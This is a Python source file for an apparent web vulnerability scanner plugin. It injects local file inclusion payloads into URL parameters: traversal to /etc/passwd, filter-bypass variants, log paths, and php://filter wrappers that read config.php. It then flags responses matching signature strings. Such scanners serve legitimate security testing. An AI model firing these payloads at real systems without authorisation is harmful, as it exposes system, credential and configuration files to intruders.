
import requests
from urllib.parse import urlparse, urlunparse, parse_qs, urlencode
from google_toolkit.core.engine import BaseScanner

class LfiScanner(BaseScanner):
    """Scans for LFI vulnerabilities in URL parameters."""

    def __init__(self, session):
        super().__init__(session)
        self.payloads = {
            # Classic
            '../../../../etc/passwd': 'root:x:0:0',
            '../../../../windows/system32/drivers/etc/hosts': 'localhost',
            # Deeper traversal
            '../../../../../../../../../../etc/passwd': 'root:x:0:0',
            # Null byte (less effective now, but classic)
            '../../../../etc/passwd%00': 'root:x:0:0',
            # Filter bypass
            '....//....//....//....//etc/passwd': 'root:x:0:0',
            '..;/..;/..;/..;/etc/passwd': 'root:x:0:0',
            # Common log files
            '/var/log/apache2/access.log': 'GET ',
            '/var/log/apache/access.log': 'GET ',
            '/var/log/nginx/access.log': 'GET ',
            # PHP Wrappers (looking for base64 encoded content)
            'php://filter/convert.base64-encode/resource=index.php': 'PD9waHAg',
            'php://filter/convert.base64-encode/resource=config.php': 'PD9waHAg',
        }

    @property
    def name(self):
        return "LFI Scanner"

    @property
    def scanner_type(self):
        return 'url'

    def scan(self, url):
        """Scans a URL for LFI vulnerabilities in its parameters."""
        parsed_url = urlparse(url)
        query_params = parse_qs(parsed_url.query)

        if not query_params:
            return

        for param in query_params:
            original_value = query_params[param][0]
            for payload, check_string in self.payloads.items():
                test_params = query_params.copy()
                test_params[param] = [payload]
                
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed_url._replace(query=new_query))

                try:
                    response = self.session.get(test_url, timeout=10)
                    if check_string in response.text:
                        yield {
                            "type": "LFI (Local File Inclusion)",
                            "url": test_url,
                            "message": f"Potential LFI in parameter '{param}' with payload: {payload}"
                        }
                        break
                except requests.exceptions.RequestException:
                    pass
